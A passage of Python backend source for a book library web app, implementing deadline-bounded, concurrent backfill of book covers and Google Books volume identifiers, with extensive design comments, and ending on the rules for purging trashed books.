def _walk_cover_waves(db: Session, batch: list[Book], ends: float) -> tuple[list[_Cover | None], bool]:
    """Fetch one cover backfill batch in waves, until it ends or the deadline cuts it.

    Answers one outcome per book of the batch, in batch order, `None` where this
    run learned nothing about it: no slot came free inside the deadline, or the
    deadline cut before its wave was submitted. And whether the deadline cut it.
    """
    # **Waves of `covers.MAX_CONCURRENT_FETCHES`, the deadline checked between
    # them, rather than one `pool.map` over the batch.** Concurrent either way,
    # because serial is one round trip per book and a thousand books at even half
    # a second each is eight minutes of waiting. Three reasons for the waves, and
    # the first changes an answer rather than a cost.
    #
    # * `next_after_id` has to be the end of the **contiguous** examined run, and
    #   submitting in batch order a wave at a time is what makes the examined set
    #   a prefix by construction. `pool.map` has the ordering but not the cut: it
    #   cannot be stopped at a wall clock without abandoning the iterator, and an
    #   abandoned fetch still writes its file, which takes the book out of the
    #   candidate set with its row left pointing at whatever it pointed at before.
    # * A submission is queued, not run, so submitting the whole batch at once
    #   puts a second member's first wave behind a hundred of somebody else's
    #   fetches. A wave never leaves more than `covers.MAX_CONCURRENT_FETCHES`
    #   queued, so the pool's own order is a queue of waves rather than of runs.
    # * It is what puts a cut on a wave boundary, which is the third of
    #   `COVER_BACKFILL_DEADLINE_SECONDS`' derivations.
    #
    # The cost, stated rather than left to be discovered: a wave's wall clock is
    # its slowest book, so idle slots appear where one `map` would have kept six
    # in flight.
    outcomes: list[_Cover | None] = [None] * len(batch)
    cut_short = False
    at = 0
    while at < len(batch):
        if deadline.left(ends) <= 0:
            cut_short = True
            break
        asked, at = _submit_cover_wave(batch, at)

        # **The deadline is spent on the slot and nowhere else**, and the two
        # spellings a reader reaches for first are both worse.
        #
        # A deadline on the **request** loses the answers already in hand: the
        # fetches that finished have written their files, so abandoning their
        # results leaves a cover behind an instance id with the row still naming the
        # remote URL it could not download, and nothing makes that book a
        # candidate again to repair it.
        #
        # Cancelling a fetch in flight cannot be done at all: a thread running
        # `covers.resolve_and_store` is not interruptible, and the file it is part
        # way through writing is `cover_store`'s to finish. So what this waits on
        # is only the part that is still a **queue position**, and
        # `Future.cancel` is what distinguishes the two: true for a submission
        # that never started, false for one that is running or done, which is then
        # read for its answer and counted.
        #
        # **The wait is therefore not a bound on the wave.** A wave that has
        # started runs to `COVER_BACKFILL_BUDGET_SECONDS`, which is the second term
        # in the hold that constant's own comment derives.
        wait([fetching for _, _, fetching in asked], timeout=max(deadline.left(ends), 0.0))

        # **Every cancel before any read, and that ordering is the hold.** A read
        # blocks for up to `COVER_BACKFILL_BUDGET_SECONDS` and this pool is process
        # wide, so with the two interleaved a worker freed during the read of one
        # offset dequeues the next one and **starts** it: its `cancel` then answers
        # False, it is waited for from its own start, and the wave drains serially
        # for one budget a book. Measured on a one slot stand-in, three books, a
        # 0.1s deadline and a 0.3s fetch: **0.919s held against the 0.400s the
        # deadline claims, the whole wave examined and the run not reporting a cut**,
        # which at the shipped figures is `24 + 6 x 12` rather than `24 + 12`.
        # Cancelling first makes every future still read one that had started at or
        # before the cut, which is what `COVER_BACKFILL_DEADLINE_SECONDS`' hold is
        # derived from, and it leaves nothing queued behind a read that raises.
        started = [(offset, book, fetching) for offset, book, fetching in asked if not fetching.cancel()]
        if len(started) != len(asked):
            # A submission that never started is a book this run never examined,
            # and so is everything after it.
            cut_short = True
        for offset, book, fetching in started:
            outcomes[offset] = _record_cover(db, book, fetching.result())
        if cut_short:
            break
    return outcomes, cut_short


def _submit_cover_wave(batch: list[Book], at: int) -> tuple[list[tuple[int, Book, Future[str | None]]], int]:
    """Submit the next wave of `_walk_cover_waves`, from `at`, and say where the one after it starts."""
    # **Every column is read here, in this thread, and never in the pool.**
    # The Session is not thread safe, and a lazy load or a refresh fired from
    # a worker is a read on this handler's session from another thread. The
    # comment this replaces claimed only the fetch ran in the pool while the
    # `lambda` it sat on read three columns there.
    asked: list[tuple[int, Book, Future[str | None]]] = []
    while at < len(batch) and len(asked) < covers.MAX_CONCURRENT_FETCHES:
        book = batch[at]
        asked.append(
            (
                at,
                book,
                covers.FETCHES_AT_ONCE.submit(
                    covers.resolve_and_store,
                    book.instance_id,
                    book.isbn,
                    book.cover_url,
                    budget=COVER_BACKFILL_BUDGET_SECONDS,
                ),
            )
        )
        at += 1
    return asked, at


# ── Store identifiers ─────────────────────────────────────────────────────────

#: Books one identifier backfill run resolves.
#:
#: **Bounded because it holds an HTTP request open while it fetches**, which is
#: `MAX_BACKFILL_BOOKS`' reason, and sized against the same thing: a reverse
#: proxy's read timeout, which for the deployments this ships to is a minute.
#: `IDENTIFIER_BACKFILL_CONCURRENCY` in flight over fifty books is
#: `ceil(50 / 6)` waves, nine, and one request is bounded by
#: `fetch.TIMEOUT_SECONDS`, so this constant alone would put the worst case at
#: **90s**.
#:
#: **This figure is not what keeps the route inside the minute.**
#: `IDENTIFIER_BACKFILL_DEADLINE_SECONDS` bounds the run's life at 40s whatever
#: the fifty is, so the arithmetic above is what the fifty would cost unbounded.
#: The fifty is what a press examines at most, which sets the presses a member
#: pays, and the paragraph below is the number to argue with.
#:
#: **Deliberately not compared with the cover backfill's hundred.** "Six at a
#: time against a six second timeout, so a hundred books is at worst 100s" is a
#: figure that does not exist. One cover book is up to three candidate checks
#: plus a download rather than one
#: request, which is why that route's per book ceiling is its own constant,
#: `COVER_BACKFILL_BUDGET_SECONDS`, rather than a request's timeout. The two routes
#: differ in the work per book, not in the timeout, so the hundred is not evidence
#: about this fifty.
#:
#: **What it costs a member is presses**, and that is the number to argue with:
#: a 900 book Play Books import is 18 of them. The response says how many are
#: left and the screen says so.
MAX_IDENTIFIER_BACKFILL: Final = 50

#: Volume lookups in flight at once during a backfill.
#:
#: **Six, derived here rather than borrowed.** A backfill runs over a whole
#: library, so an unbounded gather would open a socket per book and get this
#: deployment's address refused. The binding reason is memory:
#: `fetch.MAX_RESPONSE_BYTES` prices the pod at sixteen concurrent 2 MiB
#: responses, and `metadata.search` already spends one per member of
#: `sources.SEARCH_SOURCES`, so a backfill wider than the room a search leaves
#: could put that search over the ceiling that constant computes.
#:
#: **`covers.MAX_CONCURRENT_FETCHES` is also six and that is not evidence**, on
#: the ground `MAX_IDENTIFIER_BACKFILL` states four lines above: that route is
#: bounded by what two image services will tolerate, and this one by a metered
#: key's bill. Either may move without the other.
IDENTIFIER_BACKFILL_CONCURRENCY: Final = 6

#: The pod's slots for a backfill's outbound volume requests, held once for the
#: process rather than once per request.
#:
#: **Built here rather than in the handler body, which is the defect this
#: replaces.** The ceiling it defends belongs to the pod:
#: `fetch.MAX_RESPONSE_BYTES` prices sixteen concurrent responses and
#: `metadata.search` spends one per search source **per fan out, not per pod**:
#: the default path admits four fan outs per member, `ratelimit.METADATA_LIMIT`'s
#: 60 a minute over `metadata.SEARCH_DEADLINE_SECONDS`' 4.0s, so four fan outs'
#: responses can be live on that path alone. So this bound leaves room for one
#: fan out and **does not keep the pod under the sixteen**, which is the search
#: path's own question and has its own ticket. A semaphore built per call
#: bounds one call and enforces nothing about the pod, so nine runs of six
#: inside this route's own rate limit put 54 sockets, and **54, plus a search's
#: own fan out**, at that constant's own retention figure was about 1.99 GB of
#: parse when a search asked eight, against a pod `fetch.py` records being
#: OOMKilled at 1.8 GB once already. **The search's share is load bearing and
#: was left out of that sentence once**: 54 alone is 1.73 GB, which is under the
#: 1.8, so what carries the conclusion is the sockets a search is already holding
#: rather than this route's own. `metadata._HARDER_AT_ONCE` is the same placement
#: for the same reason and states the pool's fifteen, which `database.POOL_SIZE`
#: and `POOL_OVERFLOW` set, where this does not restate it.
#:
#: **Process wide is pod wide only because the pod runs one process.** The image
#: gives uvicorn no `--workers`, so under one this is the pod's bound and under
#: `--workers N` it becomes per worker and the sixteen is exceeded N-fold with
#: nothing going red. No test in this tree can read a `CMD` line.
#:
#: **Waited on, where `_HARDER_AT_ONCE` refuses to wait, and the difference is
#: the caller rather than the resource.** A search that loses its slot runs the
#: ordinary search and says which catalogues it asked, so a refusal there is a
#: true answer; a backfill has nothing cheaper to do, so a refusal is a retry
#: and no rows. `IDENTIFIER_BACKFILL_DEADLINE_SECONDS` is what buys the wait.
#:
#: **What a process wide bound admits, said here because a later reader will
#: assume it absent**: occupancy is observable across members, since a member
#: can read somebody else's activity off their own batch's shortfall. Six slots
#: busy, and not a title, an identifier or whose books; every public book is
#: already a candidate for everyone, so nothing is paid to close it.
_BACKFILL_LOOKUPS_AT_ONCE: Final = asyncio.Semaphore(IDENTIFIER_BACKFILL_CONCURRENCY)

#: How long one backfill run may spend waiting for slots and for answers.
#:
#: **Thirty, and three independent derivations land on it**, which is the reason
#: to prefer it to 25 or 35.
#:
#: * **The pool.** `get_current_user` checks a connection out before this runs
#:   and `get_db` returns it only after the response, so a run holds one for its
#:   whole life. **Little's law takes the hold, not this constant**, and the hold
#:   is this plus one `fetch.TIMEOUT_SECONDS`: waves are sequential and the check
#:   before each one is `left(ends) <= 0`, so an acquire admitted just under 30
#:   runs a full request after it, which `fetch.get` bounds with no retry on the
#:   path. This route's limiter allows six presses a minute, so `0.1/s x 40s` is
#:   **4 of the pool's fifteen per member**, against the 9 the route held when its
#:   worst case was 90s, which is that same quantity over that life.
#: * **The wave.** It is exactly three times `fetch.TIMEOUT_SECONDS`, so in the
#:   every-request-times-out case a cut lands where a wave would have ended
#:   anyway rather than mid wave, which is what the loop below needs.
#: * **The proxy.** Half the 60s read timeout measured on the proxy in front of
#:   this, which leaves the two queries and the commit real margin. That figure
#:   is deliberately not given a name here: it is a dependency default nobody in
#:   this deployment set, and a named constant would read as this repository's.
#:
#: **It does not make this route safe for the pool**, and a comment saying it
#: did would be the thing that stopped anybody finishing the job. It moves the
#: hold from 9 of fifteen to 4 and removes no class: the limiter keys on a
#: username, and under `AUTH_MODE=proxy` a username is free, so no arrival rate
#: bounds the adversarial case. The class goes only by not holding the session
#: across the fan out, which is larger than one sitting.
#:
#: **Not sized against the pool's 30s `database.POOL_TIMEOUT_SECONDS`, which is the
#: comparison the next reader reaches for**, because the honest handler bound is
#: this plus `fetch.TIMEOUT_SECONDS`, 40s, and that is longer. The pool's timeout is
#: a waiter's patience once the pool is empty, not a permitted hold: at 4 of
#: fifteen per member nothing waits, and where occupancy does empty the pool no
#: value of this constant saves it.
#:
#: **This figure exists because the fan out runs inside the request.** Move it
#: to a background job and this constant is deleted rather than retuned, while
#: `_BACKFILL_LOOKUPS_AT_ONCE` and the cursor both survive unchanged.
IDENTIFIER_BACKFILL_DEADLINE_SECONDS: Final = 30

#: The four outcomes `IdentifierBackfillOut` counts, as the backfill's own walk
#: labels one book.
#:
#: **A `Literal` rather than four bare strings, because the invariant is
#: published.** `IdentifierBackfillOut`'s docstring promises that `examined` is
#: the sum of these four, and the run counts them with `list.count`, so a typo in
#: one of the four calls returned 0 for that outcome, broke the promised
#: arithmetic on the wire and reported a smaller `examined`, with nothing at all
#: to say so. Against this alias `count` takes a `_Bucket | None` and mypy refuses
#: the typo.
#:
#: **It does not cover the fifth site**, `"enriched" in buckets`, which decides
#: whether to commit: `list.__contains__` takes `object`, so a typo there type
#: checks. What catches that one is behaviour rather than a type, and loudly:
#: nothing is committed, so every arm that presses twice and expects the second
#: press to examine nothing fails.
#:
#: Not an enum, which is what `enums.py` is for: these four are read only by the
#: handler that writes them, and a name in that module is a name the schema layer
#: and the migrations can reach.
_Bucket = Literal["enriched", "not_found", "unavailable", "unresolvable"]


def _resolvable_volume_id(book: Book) -> str | None:
    """This Book's Google volume id, where it carries one that may be asked about.

    **Read off the relationship rather than queried.** `book_identifiers` is a
    book-owned table with no viewer of its own, so a query over it is the shape
    `tests/test_shelf.py`'s fourth pass exists to report; a relationship read on
    a Book that came from a Shelf is scoped by construction, which is that
    docstring's own distinction. The cost is one statement per Book, and it is
    paid on a path that is about to make one HTTP request per Book.

    **Compared against the enum member without coercing the stored value.**
    `identifiers.add_identifiers` coerces both sides because it builds a key that
    has to be canonical; this is a filter for one known member, and
    `BookIdentifierScheme` is a `StrEnum`, so the comparison is exact. Coercing
    here would raise `ValueError` on a scheme this build does not know, on the
    path that enriches a book, and a row `backup.restore` wrote through Core is
    where such a value would come from.

    **`is_a_volume_id`, and what it buys is a count rather than a refusal.**
    `metadata.lookup_volume` refuses the same values, so removing this check
    would not send one anywhere: a design critic measured that, deleting it and
    running the whole backend suite green. What it buys is that an unresolvable
    row is reported as `unresolvable` rather than as Google having no such
    volume, which is the difference between "this identifier is not one" and
    "Google says no", and it saves the semaphore slot the refusal would occupy.
    Both are observable, so `test_an_unresolvable_identifier_is_counted_apart`
    fails if this goes.

    **It does not keep such a row out of `remaining`**, and a docstring here
    claimed it did. The candidate query narrows on carrying a `google_books`
    identifier and cannot narrow on its shape, so the count includes rows this
    returns None for; the cursor clears them on the pass that examines them.
    """
    for row in book.identifiers:
        if row.scheme == BookIdentifierScheme.GOOGLE_BOOKS and google_books.is_a_volume_id(row.value):
            return row.value
    return None


@router.post("/identifiers/backfill", response_model=IdentifierBackfillOut)
async def backfill_from_identifiers(
    db: DbSession,
    current_user: CurrentUser,
    after_id: Annotated[
        int,
        Query(
            ge=0,
            # Bounded above for `backfill_covers`' reason: a Python int has no
            # ceiling and SQLite's does, so an unbounded value reaches the
            # driver and raises `OverflowError` from inside the query.
            le=MAX_ROW_ID,
            description="Carry on past this book id. From the previous reply.",
        ),
    ] = 0,
) -> IdentifierBackfillOut:
    """Fill in books that carry a store's own identifier and no ISBN.

    **This is what a Google Play Books import needs, and nothing else supplies
    it.** That export carries a Google Books volume id for every book and no
    ISBN anywhere, so a book arrives with a title, an author and an exact key,
    and the only enrichment available to it was a search by that title. One
    volume id resolves to one record, with no ranking and no guess.

    **Amazon is deliberately absent.** Amazon publishes no catalogue API, so
    there is no request an ASIN could become. A book carrying only an ASIN is
    not a candidate here and is not reported as one.

    **Candidates are books with no ISBN, no Google volume already recorded, and
    a Google Books identifier.** No ISBN, because an ISBN
    is an exact key the free catalogues answer to, and spending a metered
    request on one would be the bill for nothing that
    `sources.Plan.lookup_together` refuses. No volume recorded, because that
    column is what this writes, so a book it has filled in stops being a
    candidate and this is safe to run twice. Nor a private copy whose shared
    description reaches another member, which no bulk door writes.

    It fills gaps and nothing a Member must choose: categories and the series
    stay empty here, as they do for `POST /{id}/enrich`, because nobody picked
    this record. `POST /{id}/enrich` records the volume id the same way when
    that id is what found the record.

    **Scoped to the books the caller can see**, like the cover backfill and for
    that route's stated reason: `visible_to` has no admin bypass, so each member
    repairs their own shelf rather than the privacy rule being bent to make an
    operator action work.

    **Refuses with 409 when this library does not ask Google Books**, rather
    than examining nothing and reporting a clean run. The cause is a switch and
    a key in Settings, and the reply names both.

    Batched and resumable. `next_after_id` carries on past what this run
    examined, and comes back as 0 at the end of the library so pressing again
    starts over and re-tries whatever has since become resolvable.

    **Bounded in wall clock as well as in books**, so a slow or busy Google
    leaves the batch short rather than holding the request open. A short run
    answers with whatever resolved, counts only the books it has an outcome for,
    and moves the cursor over exactly those, so pressing again resumes at the
    first book this one did not reach. The reply does not distinguish a short run
    from a complete one and does not need to: press again while `remaining` is
    above zero.
    """
    # Charges the batch's own limiter and refuses unless Google Books is asked,
    # both behind the constructor. Holding one of these means the answer was yes.
    google = catalogue_access.GoogleVolumes.for_a_batch_backfill(db, member=current_user.username)

    # `Instance.identifiers.any(...)` is a correlated EXISTS over the
    # `instances` the Shelf already joins rather than a second table in the
    # FROM, which is what `Shelf.where` admits: a clause naming another table
    # would compile to a cartesian product. It
    # narrows the candidate set in SQL so `remaining` is a count of books this
    # route can actually do something with. A private copy whose description
    # another member's copy shares takes no volume's text (owner, Q207 and
    # Q208), so `described_beyond_its_adder` leaves it out the same way.
    shelf = Shelf.seen_by(db, current_user.id).where(
        Book.id > after_id,
        Book.isbn.is_(None),
        Book.google_books_id.is_(None),
        Instance.identifiers.any(BookIdentifier.scheme == BookIdentifierScheme.GOOGLE_BOOKS),
        ~described_beyond_its_adder(),
    )
    # Paged rather than fetched whole: `total` is every candidate past the
    # cursor and the page is this batch, from one query each, where reading them
    # all to slice fifty off the front would load a library to count it.
    batch, total = shelf.page(0, MAX_IDENTIFIER_BACKFILL, Book.id.asc())

    # The id and the Book, because a Book with no resolvable identifier is
    # dropped here and the cursor still has to advance past it: it was examined,
    # it will never resolve, and leaving it out of `next_after_id` would park
    # the run on it for ever.
    pairs = [(book, _resolvable_volume_id(book)) for book in batch]

    ends = deadline.in_(IDENTIFIER_BACKFILL_DEADLINE_SECONDS)
    buckets, cut_short = await _walk_identifier_waves(pairs, google.volume, ends)

    # The unbroken examined run, which is the only thing the cursor may clear.
    #
    # **A book past the cut that did answer is still stored**, because its
    # metered request is already paid for and `evidence.apply_own_volume`
    # writes `google_books_id` (`_store_volume` has already refused a record carrying
    # another id), which takes it out of the candidate set so the next
    # press does not spend another. It is counted in no bucket, so the reply
    # understates what this run did and never overstates it.
    cleared = buckets[: next((at for at, bucket in enumerate(buckets) if bucket is None), len(buckets))]

    if "enriched" in buckets:
        # **One commit for the batch, in a thread**, which is where this differs
        # from `enrich_book` and why. That handler is a coroutine too and
        # commits inline, because it holds one dirty Book; this holds up to
        # `MAX_IDENTIFIER_BACKFILL` of them, and a flush of fifty rows on the
        # event loop is the loop stopped for every member at once.
        # `backfill_covers` gets the same property for nothing by being `def`,
        # which FastAPI runs in a threadpool; this cannot be, because it awaits.
        #
        # `_store_cover` is deliberately not called here: it is a second fetch
        # per book at the image services, which would double this route's
        # outbound cost and put it in front of a different supplier's rate
        # limit. `POST /api/books/covers/backfill` is the route for that, it is
        # already bounded against those services, and a book this run gave a
        # `cover_url` to is a candidate for it.
        #
        # **Outside every deadline scope, and it has to stay there.**
        # `asyncio.to_thread` cannot be cancelled, which `notifications.py`
        # already records: inside a scope that expires, the await is cancelled,
        # the thread keeps committing, and `get_db` closes the session under it
        # on a connection built with `check_same_thread=False`. A test for that
        # would be flaky rather than red, which is why this is a comment.
        await asyncio.to_thread(db.commit)

    # **The books this run has an outcome for, which is not always the batch.**
    # A book with no resolvable identifier is examined for free, as before; a
    # book the deadline never got a slot for is not examined at all, and neither
    # is anything after it, so every count here is over the prefix and the four
    # still sum to `examined`, which is what keeps the wire shape unchanged.
    examined = len(cleared)
    enriched = cleared.count("enriched")
    not_found = cleared.count("not_found")
    unavailable = cleared.count("unavailable")
    unresolvable = cleared.count("unresolvable")
    remaining = total - examined
    logger.info(
        "Identifier backfill: examined %d of %d, enriched %d, "
        "no such volume %d, unavailable %d, unresolvable %d, %d left%s",
        examined,
        len(batch),
        enriched,
        not_found,
        unavailable,
        unresolvable,
        remaining,
        ", cut short by the deadline" if cut_short else "",
        extra=logs.event(
            "identifier_backfill.completed",
            examined=examined,
            of=len(batch),
            enriched=enriched,
            not_found=not_found,
            unavailable=unavailable,
            unresolvable=unresolvable,
            remaining=remaining,
            cut_short=cut_short,
        ),
    )
    return IdentifierBackfillOut(
        examined=examined,
        enriched=enriched,
        # **Reported apart from `not_found`, and folding them was a finding.**
        # Both are permanent, which is the argument for one number; only one of
        # them is Google's answer, which is the argument against, and the screen
        # said "Google has no record for these" about rows no request was ever
        # made for. Separating them also puts `_resolvable_volume_id`'s shape
        # check on the wire, so deleting it fails a test rather than changing a
        # log line nothing reads.
        not_found=not_found,
        unavailable=unavailable,
        unresolvable=unresolvable,
        remaining=remaining,
        # **The last book of the unbroken examined run, never the last book of
        # the batch.** `batch[-1].id` would skip every book a cut dropped for a
        # whole pass of the library, and they would come back only when the
        # cursor wrapped to 0. Where the run examined none of them it is
        # `after_id` unchanged, so the next press resumes where this one stood.
        # 0 at the end, so the next press starts over rather than answering
        # nothing for ever.
        #
        # **A cut can never report the library finished**, which is the one way
        # this could lose books: a cut means at least one book of the batch has
        # no outcome, so `examined <= len(batch) - 1 <= total - 1`, so
        # `remaining >= 1` and the cursor moves over the prefix rather than to 0.
        next_after_id=((batch[examined - 1].id if examined else after_id) if remaining > 0 else 0),
    )


#: One catalogue question by one exact key, as an asking type's bound method answers it.
#:
#: **The bound method rather than the asking type**, because naming
#: `catalogue_access.Enquiry` or `GoogleVolumes` outside the door, an annotation
#: included, is what `tests/test_catalogue_access.py`'s
#: `test_nothing_outside_the_door_builds_an_asking_type_by_hand` refuses. The
#: handler builds the door through its named constructor and hands a helper
#: only the question it asks.
type _AskByKey = Callable[[str], Awaitable[metadata.Lookup]]


async def _resolve_volume(volume: _AskByKey, volume_id: str, ends: float) -> metadata.Lookup | None:
    """One volume lookup for `backfill_from_identifiers`, or `None` where no slot came free in time.

    **The deadline is spent on the acquire and nowhere else**, and the two
    spellings a reader reaches for first are both worse than no deadline.

    `deadline=` threaded down to `fetch` is the shape `authority.py` uses,
    so it is the first thing a reader of that precedent copies, and it
    **bounds nothing here**: `deadline.left` is consulted when a request
    starts, and a coroutine parked on `acquire` has not started one. It
    would leave this handler's connection checked out for as long as the
    queue is long, which is the whole reason the deadline exists, and it
    widens three signatures to do it.

    `asyncio.timeout` around the `gather` **loses the whole batch**: the
    children that already answered are unreachable through a cancelled
    gather, so nothing merges, nothing commits, the caller gets a 500, and
    up to `MAX_IDENTIFIER_BACKFILL` metered requests are spent on a cursor
    that cannot advance, so the member presses again and spends them again.

    `asyncio.wait(timeout=)` cancelling the stragglers is refused for a
    narrower reason: `for_a_batch_backfill` charges the limiter before a
    slot is sought and a cancelled Google request is already charged, so
    cancelling a lookup in flight spends a metered request for nothing.

    **Cancelling a pending acquire leaks no slot**, which is what makes this
    safe rather than hoped: `asyncio.Semaphore.acquire` restores the count
    and wakes the next waiter when its own wait is cancelled. Remove the
    timeout and a starved run holds the request and the connection open for
    as long as somebody else's batch takes.
    """
    try:
        async with asyncio.timeout(deadline.left(ends)):
            await _BACKFILL_LOOKUPS_AT_ONCE.acquire()
    except TimeoutError:
        return None
    try:
        return await volume(volume_id)
    finally:
        _BACKFILL_LOOKUPS_AT_ONCE.release()


def _store_volume(book: Book, volume_id: str, result: metadata.Lookup) -> _Bucket:
    """Fold one identifier backfill answer into its Book, and name the outcome it counts as."""
    if result.outcome is metadata.Outcome.NOT_FOUND:
        return "not_found"
    if not result.found or result.record is None:
        return "unavailable"
    # **A volume served under another id is not proven this Book's**, and
    # counts as Google having none, before anything is written. `evidence`
    # would write its other columns and withhold the id, leaving the Book a
    # candidate that reports `enriched` on every press; and those columns
    # would commit only when some other Book of the batch enriched.
    #
    # **Whether Google ever does this is unmeasured**, for a merged or a
    # canonical volume say, and the log line is how it gets measured. Where
    # it does, those Books stay candidates reported `not_found` rather than
    # being written.
    if result.record.google_books_id != volume_id:
        logger.info(
            "Google served volume %s for requested volume %s; not written",
            clipped(result.record.google_books_id),
            clipped(volume_id),
            extra=logs.event("google_volume.mismatched"),
        )
        return "not_found"
    # Bounded inside `evidence`, exactly as for `enrich_book`: this is
    # whatever Google answered. `apply_own_volume` rather than
    # `apply_record`, because the candidate rule above needs
    # `google_books_id` written and nothing else of this record's that a
    # Member never selected.
    evidence.apply_own_volume(book, result.record, volume_id, evidence.Policy.FILL_GAPS)
    # A candidate has no `google_books_id`; `google_books.lookup_by_volume_id`
    # answers only for a payload whose `id` **is a volume id**, so it is
    # twelve characters and fits `GOOGLE_BOOKS_ID_MAX`; `evidence` writes
    # it. An answered book whose record carries the asked id therefore
    # always gains a field.
    #
    # **The middle clause is the one that has to be enforced rather than
    # stated, and it was stated first.** With only a type check on the `id`,
    # a sixty character one was dropped by `BookMatch` before `evidence`
    # saw it: nothing written, the Book still a candidate, `enriched: 1` on
    # every press for ever. Found by a design critic as the defect the
    # removal of `unchanged` had moved one layer up.
    return "enriched"


async def _walk_identifier_waves(
    pairs: list[tuple[Book, str | None]], volume: _AskByKey, ends: float
) -> tuple[list[_Bucket | None], bool]:
    """Resolve one identifier backfill batch in waves, until it ends or the deadline cuts it.

    Answers one bucket per pair, in batch order, `None` where this run learned
    nothing about the book: no slot came free inside the deadline, or the
    deadline cut before its wave started. And whether the deadline cut it.
    """
    # **Waves of `IDENTIFIER_BACKFILL_CONCURRENCY` lookups, the deadline checked
    # between them, rather than one `gather` over the whole batch.** Three
    # reasons, and the first changes an answer rather than a cost.
    #
    # * `next_after_id` has to be the end of the **contiguous** examined run,
    #   and going in batch order is what makes the examined set a prefix by
    #   construction. Read off the order the semaphore woke its waiters it would
    #   rest on `asyncio.Semaphore` being FIFO, which CPython is today and
    #   promises nowhere.
    #
    #   **The prefix does not depend on FIFO. Fair progress under contention
    #   does.** A second member's six waiters sit ahead of the first member's next
    #   wave only because the wakeups are ordered; without that order, one member
    #   pressing flat out keeps all six slots occupied, since four runs in flight
    #   each want six of six, and everybody else's press resolves nothing while
    #   spending one of their own six. Bounded in damage, not in reach: a starved
    #   run answers 200, spends no metered request and leaves the cursor where it
    #   stood, so it costs the feature rather than data, and the presser's
    #   username is free under `AUTH_MODE=proxy`.
    # * One `gather` over fifty books enqueues fifty acquires at once, so a
    #   second member's run queues behind all fifty: at six at a time and
    #   `fetch.TIMEOUT_SECONDS` each that is up to 83s of slot time, longer than
    #   any deadline that fits inside the proxy's minute, so their batch would
    #   resolve approximately nothing whatever this deadline's value is. A wave
    #   never leaves more than `IDENTIFIER_BACKFILL_CONCURRENCY` pending.
    # * It is what puts a cut on a wave boundary, which is the third of
    #   `IDENTIFIER_BACKFILL_DEADLINE_SECONDS`' derivations.
    #
    # The cost, stated rather than left to be discovered: a wave's wall clock is
    # its slowest member, so idle slots appear where one gather would have kept
    # six in flight. `ceil(50 / 6)`, the nine waves `MAX_IDENTIFIER_BACKFILL`
    # models this route as, is the ceiling: a batch with unresolvable rows in it
    # runs fewer, because a wave is filled by lookup rather than by book.
    buckets: list[_Bucket | None] = [None] * len(pairs)
    cut_short = False
    at = 0
    while at < len(pairs):
        if deadline.left(ends) <= 0:
            cut_short = True
            break
        # **A wave is six lookups, not six books**, and the difference is the
        # throughput of a library this route exists for. Sliced off `pairs`
        # instead, a wave holding k unresolvable rows ran `6 - k` requests and
        # still spent one request's latency, so a half unresolvable library
        # examined about half as many books per press inside the same deadline
        # and a wholly unresolvable one spent a wave on nothing. That is not a
        # spare case: `IdentifierBackfillOut`'s own docstring records a library
        # whose rows are all unresolvable, because the candidate query narrows on
        # carrying a `google_books` identifier and cannot narrow on its shape.
        #
        # **It costs the prefix nothing**, which is the only thing that could
        # have refused it: the span is still contiguous in batch order and still
        # walked in that order, so everything before the first book that got no
        # slot still has an outcome. What it does change is that a wave's span in
        # books is no longer six, so the nine waves `MAX_IDENTIFIER_BACKFILL`
        # models this route as is now a ceiling rather than a count.
        asked, at = _fill_identifier_wave(pairs, at, buckets)
        # `return_exceptions` is not set, for `metadata.lookup`'s reason: every
        # source turns its own failures into an outcome, so an exception
        # escaping one is a bug worth seeing rather than a network condition to
        # absorb. **Empty needs no guard here and does under `asyncio.wait`**,
        # which raises `ValueError` on an empty set where `asyncio.gather()`
        # returns `[]`; a library whose every row is unresolvable reaches this
        # with nothing asked, and `metadata._within_deadline`'s docstring records
        # that defect shipping once.
        answers = await asyncio.gather(*(_resolve_volume(volume, value, ends) for _, _, value in asked))
        for (offset, book, value), answer in zip(asked, answers, strict=True):
            if answer is None:
                cut_short = True
                continue
            buckets[offset] = _store_volume(book, value, answer)
        if cut_short:
            break

    return buckets, cut_short


def _fill_identifier_wave(
    pairs: list[tuple[Book, str | None]], at: int, buckets: list[_Bucket | None]
) -> tuple[list[tuple[int, Book, str]], int]:
    """The next wave of `_walk_identifier_waves`, from `at`, and where the one after it starts.

    Fills the wave by lookup rather than by book: a pair with no resolvable
    identifier is marked `unresolvable` in `buckets` as the walk passes it.
    """
    asked: list[tuple[int, Book, str]] = []
    while at < len(pairs) and len(asked) < IDENTIFIER_BACKFILL_CONCURRENCY:
        book, value = pairs[at]
        if value is None:
            # No request to make, so no slot to wait for: examined for free,
            # exactly as it was before this route had a deadline. Marked as
            # the walk passes it, which is what keeps the examined set
            # contiguous while the wave is filled by lookup rather than by
            # book.
            buckets[at] = "unresolvable"
        else:
            asked.append((at, book, value))
        at += 1
    return asked, at


# ── Trash ─────────────────────────────────────────────────────────────────────
#
# Deleting parks a row rather than dropping it. Three things follow from that,
# and each is somewhere a naive soft delete goes wrong.


def _purgeable_by(book: Book, user: User, *, deliberate: bool) -> bool:
    """Whether `user` may delete the trashed `book` for good: they added it,
    or nobody is recorded as adding it, they are an admin, and the purge is
    `deliberate`.

    `deliberate` is whether the caller asked for this Book to go: true on the
    two purge routes, false on the add door, which purges a holder only to
    make room. The owner gave an admin the Books nobody added to delete on
    purpose; the add door still purges only the caller's own, so an admin's
    scan does not silently destroy a Book some member trashed and could still
    restore.

    The trash view, `Shelf.trashed_by`, is wider than this: it lists every
    member's trashed public Books, which any of them may put back but only the
    one who added it may destroy. "Added" is `added_by_user_id`, since nothing
    records who trashed a row. An admin gets no exception for a Book another
    member added, unlike `book_for_owner`; only a row with no adder, which no
    member could otherwise ever purge, is theirs. Both purge routes and the
    add door ask this, so the rule has one spelling.
    """
    if book.added_by_user_id is None:
        return deliberate and user.is_admin
    return book.added_by_user_id == user.id


def _deliberately_purgeable_by(user: User) -> ColumnElement[bool]:
    """`_purgeable_by(..., deliberate=True)` as a narrowing of a shelf, so an empty
    trash walks only the Books it may destroy.

    **Not a second home of the rule**: `_purging` still asks `_purgeable_by` of every
    Book, so a drift here can only leave a Book in the trash, never destroy one the
    rule refuses. Without it a step walks the Books it refuses: a withdrawn set puts
    its Books, which no member may destroy, in every member's trash, and a step that
    spends its budget on them answers `truncated` having purged nothing, and every
    repeat restarts on the same ones.
    """
    own = Book.added_by_user_id == user.id
    return or_(own, Book.added_by_user_id.is_(None)) if user.is_admin else own


def _purge(book: Book, db: Session) -> None:
    """Delete a trashed book for good, and its further images' files once the
    caller's transaction commits.

